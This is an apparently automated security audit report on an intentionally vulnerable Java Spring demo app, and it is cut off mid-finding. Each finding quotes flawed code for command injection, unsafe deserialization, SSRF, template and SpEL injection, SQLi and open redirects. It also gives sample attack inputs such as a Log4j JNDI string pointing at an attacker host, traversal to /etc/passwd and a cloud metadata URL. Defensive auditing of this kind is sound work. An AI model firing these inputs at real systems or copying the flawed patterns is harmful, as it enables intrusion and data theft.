
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI service exposed on a well-known registry port
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-306
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The server exports a remote object and publishes it in the default RMI registry without authentication, authorization, encryption, or integrity protection. Anyone able to reach port 1099 or the exported endpoint can enumerate/invoke the published `Hello` interface; depending on the actual `Hello` contract and JVM/registry deployment, this can enable arbitrary remote invocation against the exported object and enable RMI-based attacks. It should only be run on a restricted network or replaced with an authenticated, authorized transport with a secured registry/endpoint.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a shell command string executed by `sh -c`. An attacker can supply shell metacharacters (e.g. `/tmp; <command>`, `$(...)`, backticks) to execute arbitrary commands in the context of the application process. Because the output is returned in the HTTP response, the attacker can read command output directly (e.g., sensitive files) with no additional privileges required.

### [CRITICAL] OS command injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` header is concatenated into a `sh -c` command. Any client that can send an arbitrary `Host` header can inject shell metacharacters and run arbitrary commands, with the command's output returned in the response. This endpoint is exposed with no authentication or header validation.

### [HIGH] Shell command injection via filter-bypassable `filepath` in `/codeinject/sec`
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: User input is passed through a blacklist filter and then still appended to a `sh -c` command string. Blacklist-based filtering of shell input is reliably bypassed (alternative command separators, quoting tricks, substitution syntax, encoding). Any input that survives the filter but still contains shell metacharacters is executed, yielding arbitrary command execution. The design should avoid shell interpretation entirely or strictly validate/whitelist the value.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected arbitrary Origin with credentials enabled (CORS misconfiguration)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942 / CWE-346
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint copies the attacker-supplied `Origin` request header verbatim into `Access-Control-Allow-Origin` while also sending `Access-Control-Allow-Credentials: true`. Any website can make cross-origin requests with credentials (cookies) from a victim's browser; the browser will accept the response, exposing authenticated data / enabling authenticated cross-site actions. There is no origin whitelist or validation, so it works for any origin.

### [MEDIUM] Credentialed CORS reflection relying on an unverified/bypassable origin check
- **File**: `src/main/java/org/joychou/controller/Cors.java:110`
- **CWE**: CWE-942
- **Evidence**:
```java
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: Credentialed CORS is enabled whenever `SecurityUtil.checkURL` returns non-null for the supplied Origin. The safety depends entirely on that helper's correctness; if its whitelist/checking logic is bypassed (e.g., mismatch in normalization, scheme/host handling, or a loose check), any origin passing the weak check can read credentialed responses. Additionally, when `Origin` is absent the code reaches `setHeader(..., origin)` with a null value, producing an error path and an incoherent response — the null-origin case should be explicitly rejected rather than reflected.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure deserialization in `/rememberMe/vuln` via unauthenticated cookie payload
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```
Cookie cookie = getCookie(request, Constants.REMEMBER_ME_COOKIE);
...
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);
ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: The endpoint decodes a base64-encoded `rememberMe` cookie and passes it to `ObjectInputStream.readObject()` with no class restriction. Any unauthenticated remote attacker who sets the cookie can supply a malicious serialized object (e.g., Commons-Collections/spring-core gadget chains) and achieve arbitrary code execution on the server. This is the endpoint demonstrated with the ysoserial CommonsCollections gadget in the class Javadoc. Full host compromise is possible.

### [CRITICAL] Unsafe Jackson deserialization with default typing in `/jackson`
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:90-93`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` combined with `readValue(payload, Object.class)` lets the attacker control which classes are instantiated from an attacker-supplied JSON `payload` query parameter. With gadget classes on the classpath this enables arbitrary object instantiation / remote code execution, and the attacker need not be authenticated.

### [MEDIUM] Silent error handling and stack-trace disclosure in `/jackson`
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:95-97`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (IOException e) {
    e.printStackTrace();
}
```
- **Explanation**: Exceptions are printed to stderr/log and the endpoint returns an empty response, leaking internal details (class names, paths, library versions) and providing attackers with a reliable oracle for probing which classes/gadgets are available. This aids exploitation of the deserialization flaw above.

### [LOW] No authentication/authorization or CSRF protection on gadget-triggering endpoints
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:36-37` (and `:61-62`, `:88-89`)
- **CWE**: CWE-306
- **Evidence**:
```
@RequestMapping("/rememberMe/vuln")
public String rememberMeVul(HttpServletRequest request)
```
- **Explanation**: All three endpoints are unauthenticated `@RequestMapping` handlers. Combined with the deserialization flaws, any external client (or browser via cross-site request) can trigger the gadget without credentials.

Note: `/rememberMe/security` uses `AntObjectInputStream` as an attempted mitigation, but it still deserializes untrusted cookie data; it only reliably blocks classes on a blacklist and cannot defend against classes not on the list or unknown gadget chains, so it is not a sound defense.

## src/main/java/org/joychou/controller/Fastjson.java

### [SEVERITY] HIGH/CRITICAL] Unsafe deserialization of attacker-controlled input via Fastjson
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: `params` is raw attacker-controlled `@RequestBody` content passed directly to `JSON.parseObject(...)` with no `Feature` restrictions (no `Feature.DisableAutoType` / safe mode). Fastjson's auto-type handling can instantiate arbitrary classes, enabling a gadget chain that leads to remote code execution. The `main()` method in the same file demonstrates exactly the intended exploit class (an Xalan/Transformer gadget targeting `TemplatesImpl`, executed via `JSON.parseObject(payload, Feature.SupportNonPublicField)`). An attacker who can POST to `/fastjson/deserialize` can achieve server-side code execution and full impact on the host. Fix by disabling auto-type (e.g. `JSON.parseObject(params, Feature.DisableAutoType)` / use a safe parser), or replace with a typed POJO binding.

### [SEVERITY] LOW] NullPointerException / error response on missing field
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:24`
- **CWE**: CWE-248
- **Evidence**:
```
return ob.get("name").toString();
```
- **Explanation**: If the JSON body has no `name` key or `get("name")` returns null, `.toString()` throws, which the catch block converts into an HTTP 200 response containing the exception stack — leaking internal class names/paths to the caller and providing minor information disclosure. Not exploitable on its own, but the exception text (including versions and stack frames) is returned to the client.

_Note: the `main()` method embeds a ready-made deserialization payload and should not be shipped in production; it is proof-of-concept code for the vulnerability above, not a separately exploitable path beyond the POST endpoint._

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal in arbitrary file upload endpoint
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is used directly as the destination path under `/tmp/` without any sanitization. A malicious filename such as `../../target/classes/webapp/shell.jsp` (or an absolute/normalized path where supported) causes `Files.write` to write attacker-controlled bytes to an arbitrary filesystem location writable by the application. There is no validation of this endpoint at all — any file type is accepted and stored. An attacker can overwrite existing files (e.g., web-accessible content, application config, or scheduled scripts) and achieve code execution / integrity loss.

### [HIGH] Path traversal in picture upload endpoint
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Although the picture endpoint checks the suffix, MIME type, and verifies the content is a real image (via `ImageIO.read` on a temp file), the final write still uses the unsanitized original filename. A filename like `../../some/path/evil.jpg` passes the `.jpg` whitelist and image-content checks, and the file is then written to an arbitrary location outside `/tmp/`. An attacker can place attacker-content files (image-encoded payloads) anywhere on the filesystem, including within the web root if one is reachable.

### [MEDIUM] Blacklist-based MIME validation and unvalidated write in picture upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:113`
- **CWE**: CWE-434
- **Evidence**:
```
String[] mimeTypeBlackList = {
        "text/html",
        "text/javascript",
        "application/javascript",
        "application/ecmascript",
        "text/xml",
        "application/xml"
};
for (String blackMimeType : mimeTypeBlackList) {
    if (SecurityUtil.replaceSpecialStr(mimeType).toLowerCase().contains(blackMimeType)) {
```
- **Explanation**: The MIME check is a blacklist that can be bypassed with unlisted/spoofed content types (the client-supplied `getContentType()` is attacker-controlled). The mitigation relies on `ImageIO.read` to detect non-images, which is good, but the check only inspects the temporary file written in `convert()` — the final write target is derived from the untrusted filename, so a filename that passes validation can still land in an unintended location (see path traversal above). Additionally, `convert()` at line 176 does `fileName.substring(fileName.lastIndexOf("."))`, which throws `StringIndexOutOfBoundsException` for dotless filenames (a minor robustness/DoS issue) and the random temp path is a `static` field, allowing concurrent requests to race/overwrite each other's temp files.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Jwt token cookie set without HttpOnly
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT is delivered in a cookie but `cookie.setHttpOnly(true)` is never set. After any XSS or script-injection in the application, client-side JavaScript can read `USER_COOKIE` and exfiltrate the JWT/token, allowing the attacker to reuse the authenticated session outside the browser or send it to third parties. Add `HttpOnly` (and consider an explicit `SameSite`) to the cookie.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4j JNDI injection via unsanitized request-controlled log message
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` query parameter is used directly as the log message instead of as a parameterized argument. With a vulnerable Log4j 2 version, a request such as `/log4j?token=${jndi:ldap://attacker-host:1389/x}` causes Log4j to perform attacker-controlled JNDI lookups, which can lead to remote code execution, data exfiltration, or internal network access depending on the environment and attacker infrastructure. The embedded PoC in `main()` also confirms this is intended as a vulnerable demonstration rather than a parameterized log call.

### [LOW] Sensitive/user-controlled value reflected unsanitized in HTTP response
- **File**: `src/main/java/org/joychou/controller/Log4j.java:21`
- **CWE**: CWE-20
- **Evidence**:
```
return token;
```
- **Explanation**: The raw attacker-controlled `token` is returned in the response body. While not by itself an exploitable XSS sink in this plain-text RestController context, it can expose attacker-supplied payload/injection strings and complicate sanitization/encoding controls if the response content type or frontend handling is not explicitly restricted. Logging should be replaced with parameterized logging and reflected user input should be encoded/validated as required.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Unauthenticated arbitrary file read via path traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `/path_traversal/vul` endpoint accepts a user-controlled `filepath` and reads it directly with no allowlist, normalization, or access control, returning the file contents base64-encoded. An attacker can request `?filepath=../../../../../etc/passwd` or an absolute path such as `/etc/passwd` and exfiltrate arbitrary readable files, including application secrets and system files.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Unrestricted user-controlled expression execution (arbitrary code execution)
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code) / CWE-502 context
- **Evidence**:
```
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    ...
    QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
    // ... not present here
    Object r = runner.execute(express, context, null, true, false);
```
actual:
```
Object r = runner.execute(express, context, null, true, false);
```
(no `setForbidInvokeSecurityRiskMethods` / `addSecureMethod` restrictions in `/vuln1`, unlike `/sec`)
- **Explanation**: The `/vuln1` endpoint takes the raw request body and evaluates it with `ExpressRunner.execute(...)` without any security-risk method blacklist or allowlist (compare `/sec`, which sets `setForbidInvokeSecurityRiskMethods(true)` and restricts to `String#length`). An unauthenticated attacker can submit a QLExpress expression that invokes dangerous methods such as `java.net.URLClassLoader#loadClass` / `.newInstance()` (as shown in the file's own comment, e.g. `classLoader.loadClass('Hello').newInstance()` with an attacker-chosen URL), leading to remote class loading and arbitrary code execution. Returning `r.toString()` also leaks expression results.

_No other vulnerabilities found beyond the above._

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Command injection via Runtime.exec (unauthenticated RCE)
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: Unauthenticated HTTP GET endpoint passes the raw `cmd` request parameter to `Runtime.exec(String)`, which invokes a shell/command interpretation. An attacker can run arbitrary commands (e.g., `/rce/runtime/exec?cmd=whoami`), achieving full remote command execution with the application's privileges and reading command output in the response.

### [CRITICAL] Command injection via ProcessBuilder with shell (unauthenticated RCE)
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The `cmd` parameter is embedded directly into `/bin/sh -c` without any validation, allowing arbitrary shell commands from an unauthenticated caller (per the included POC `/rce/ProcessBuilder?cmd=whoami`). Full RCE with output returned via `sb.toString()`.

### [CRITICAL] Remote script loading and evaluation (unauthenticated RCE)
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-95
- **Evidence**:
```
ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The attacker-controlled `jsurl` is inserted into a `load()` call and evaluated by the Nashorn JS engine. Any remotely hosted JavaScript can be fetched and executed, and since Rhino/Nashorn contexts expose Java interop, this yields arbitrary code execution, including `java.lang.Runtime.exec(...)` (as shown in the POC comment). Unauthenticated remote-code-execution vector.

### [CRITICAL] Unsafe YAML deserialization (unauthenticated RCE)
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` uses the default Constructor, which allows instantiation of arbitrary Java classes. The request parameter `content` is passed straight to `y.load()`, enabling YAML gadget-chain exploitation (e.g., remote class loading via `URLClassLoader` as in the documented payload). This is remote code execution from an unauthenticated endpoint. (Note the sibling `/sec/yarm` at line 116 correctly uses `SafeConstructor`, but the vulnerable endpoint remains open.)

### [CRITICAL] Unauthenticated arbitrary Groovy code execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-95
- **Evidence**:
```
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: `content` from the request is passed directly to `GroovyShell.evaluate()`, executing attacker-supplied Groovy code (e.g., `"open -a Calculator".execute()`). Unauthenticated remote code execution with the application's privileges.

### [HIGH] Static main method executing a shell command
- **File**: `src/main/java/org/joychou/controller/Rce.java:135`
- **CWE**: CWE-78
- **Evidence**:
```
public static void main(String[] args) throws Exception{
    Runtime.getRuntime().exec("touch /tmp/x");
}
```
- **Explanation**: The embedded `main` entrypoint executes an OS command unconditionally. It is limited by requiring invocation of the main method rather than an HTTP request, but it is a hard-coded command execution path and is part of the same intentional-RCE class; it should not ship in a deployable artifact.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL injection via string concatenation in JDBC endpoint
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed via `Statement`. An unauthenticated attacker can inject arbitrary SQL (e.g. `username=' or '1'='1`) and read or modify the `users` table, including credentials returned by the endpoint.

### [CRITICAL] SQL injection via incorrect PreparedStatement use
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although a `PreparedStatement` is created, the attacker-controlled value is embedded in the SQL string before preparation, so the prepared statement provides no injection protection. The same injection attack as the `/jdbc/vuln` endpoint applies.

### [CRITICAL] MyBatis dynamic-query SQL injection endpoints
- **File**: `src/main/java/org/joychou/controller/SQLI.java:182`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
and
```
return userMapper.findByUserNameVuln02(username);
```
(`/mybatis/vuln01` line 182, `/mybatis/vuln02` line 193) and
```
return userMapper.findByUserNameVuln03(sort);
```
(`/mybatis/orderby/vuln03` line 203)
- **Explanation**: These endpoints pass request parameters to mapper methods explicitly designed for vulnerable queries (per the documented examples, e.g. `select * from users where username = 'joychou' or '1'='1'` and `order by` injection via `sort=id desc--`). Any injection-capable mapper implementation behind these calls is exposed directly to unauthenticated users.

### [HIGH] Credential exposure in endpoint response and logs
- **File**: `src/main/java/org/joychou/controller/SQLI.java:70`
- **CWE**: CWE-200
- **Evidence**:
```
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
logger.info(info);
```
(repeated at lines 114-118, 157-160)
- **Explanation**: The endpoints return the `username` and `password` of matching rows in the HTTP response body and also write them to logs. Combined with the injectable `/jdbc/vuln`, `/jdbc/ps/vuln`, and `/mybatis/vuln01-03` endpoints, an attacker can dump the entire user password table and obtain application credentials.

### [MEDIUM] Verbose/sensitive logging of credential data
- **File**: `src/main/java/org/joychou/controller/SQLI.java:66`
- **CWE**: CWE-532
- **Evidence**:
```
logger.info(sql);
```
plus
```
logger.info(info);
```
- **Explanation**: The full SQL (containing attacker-supplied input) and the resulting `username: password` records are written to the application log, leaking injected input and plaintext passwords into log files accessible to log aggregation systems and operators.

Note: the secure variants in this file (`/jdbc/sec`, `/mybatis/sec01-03`, and the `SecurityUtil.sqlFilter`-protected `orderby/sec04`) do use parameterized queries or filtering and are not flagged. The two `/jdbc/vuln`-style endpoints return credentials intentionally as part of the demo's vulnerable design, but they are exploitable and are reported above.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unauthenticated arbitrary-URL file download / SSRF via `/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
    response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
    URL u = new URL(url);
    ...
    inputStream = u.openStream(); // send request
```
- **Explanation**: The endpoint takes a fully user-controlled URL with no protocol, host, or IP validation and streams the response body back to the caller. It is documented to support `file:///etc/passwd`, so an attacker can read arbitrary files on the server (`file://`), internal services (`http://169.254.169.254/...`), and any other reachable internal resource — full SSRF with response disclosure, plus response-body reflection for internal network services.

### [HIGH] Unauthenticated SSRF via `/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: No protocol/host allowlist (unlike the `/sec` variant). `HttpUtils.URLConnection` performs the request against an attacker-supplied URL over any protocol (`file`, `http`, `ftp`, `jar`, etc.), enabling internal network access and local file read via `file:///etc/passwd`.

### [HIGH] Unauthenticated SSRF via `/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: Same pattern — user-controlled URL with no validation, allowing SSRF to internal services and cloud metadata endpoints.

### [HIGH] Unauthenticated SSRF via `/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: No SSRF check; the async HTTP client fetches attacker-supplied URLs, enabling internal network requests and file/protocol access.

### [HIGH] Unauthenticated SSRF via `/restTemplate/vuln1` and `/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}

@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both endpoints forward an attacker-controlled URL to a Spring `RestTemplate` with no validation or redirect restriction enforcement (vuln1 is documented as banning redirects via a separate service, but offers no input validation), giving full SSRF.

### [HIGH] Unauthenticated SSRF via `/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: Hutool `HttpUtil.get` is called with an unvalidated URL, permitting requests to internal services and cloud metadata endpoints.

### [HIGH] DNS-rebinding SSRF bypass via `/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl", "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint globally lowers negative-DNS-cache TTL to zero at runtime (a process-wide, attacker-reachable change to Java network security state) and relies on `checkSSRFWithoutRedirect`, which does not defend against DNS rebinding (time-of-check vs. time-of-use). An attacker who controls the domain can resolve to an internal/loopback address shortly after validation, bypassing the check and reaching internal services.

### [MEDIUM] Exception/internal error messages and output returned to clients
- **File**: `src/main/java/org/joychou/controller/SSRF.java:62`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
} catch (SSRFException | IOException e) {
    return e.getMessage();
}
```
- **Explanation**: Throughout the controller, raw exception messages (which can contain internal URLs, stack context, and connection details) are returned to unauthenticated callers rather than a generic error. This aids attackers in probing internal network topology and validates that requests are reaching real services.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Unauthenticated Server-Side Template Injection via Apache Velocity `evaluate` leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    VelocityContext context = new VelocityContext();
    ...
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: `template` is user-controlled request input (`@GetMapping("/velocity")`, no authentication/authorization, no sanitization) passed directly to `Velocity.evaluate(...)`. Velocity evaluates the string as a template, so attacker-supplied template expressions execute against the server JVM. This is a well-known unauthenticated SSTI/RCE primitive: the endpoint is publicly reachable and executes logic in the context of the application process (filesystem, network, and OS access under that process's privileges). The in-source comment even illustrates that arbitrary class/method reflection and command execution are achievable; I am not reproducing the working payload. Fix: do not evaluate raw user input — use a sandboxed/strict-mode renderer, bind data into a context and let templates come from trusted files, or reject user templates entirely. Do not rely on `Velocity.evaluate` with request-derived strings.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] Unauthenticated SpEL injection / RCE via untrusted expression input
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917 (Improper Control of Directives in Dynamically Evaluated Code)
- **Evidence**:
```
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The HTTP request parameter `value` is parsed and evaluated directly by SpEL without any input validation or restrictive evaluation context. An attacker supplies an attacker-controlled expression and causes the application to evaluate it, enabling execution of dangerous SpEL operations (the class comment itself notes command execution via `T(java.lang.Runtime)...`). This results in server-side code execution and full impact on the host/process.

### [CRITICAL] Unauthenticated SpEL injection with StandardEvaluationContext
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917 (Improper Control of Directives in Dynamically Evaluated Code)
- **Evidence**:
```
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: Here the attacker-controlled `value` is parsed with `TemplateParserContext` and evaluated against a full `StandardEvaluationContext`, which permits the same unsafe expression evaluation path. Any remote caller can submit a malicious SpEL expression and trigger server-side code execution through the response path.

_No vulnerabilities found._ (for `spel_sec` and `main`)

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via unvalidated `url` parameter in `redirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:31`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The controller reflects the attacker-supplied `url` directly into the redirect response with no host/path validation. An attacker can send `/urlRedirect/redirect?url=https://evil.example/phish` and the user is immediately forwarded off-site, enabling phishing, OAuth/token leakage, and trusted-domain link abuse.

### [HIGH] Open redirect via unvalidated `Location` header in `setHeader`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:40`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is written verbatim into the `Location` header. Any external URL (or protocol-relative URL) is honored, giving an attacker an arbitrary 301 redirect from a trusted origin, suitable for phishing and credential/session capture.

### [HIGH] Open redirect via unvalidated `sendRedirect` in `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:52`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `HttpServletResponse.sendRedirect(url)` performs the redirect to whatever the `url` parameter contains, with no whitelisting. This yields an unauthenticated open redirect usable for phishing, session-token harvesting, and bypassing externally-validated links.

### [MEDIUM] Unvalidated internal forward to attacker-controlled path
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:64`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-918-ish internal dispatch
- **Evidence**:
```
String url = request.getParameter("url");
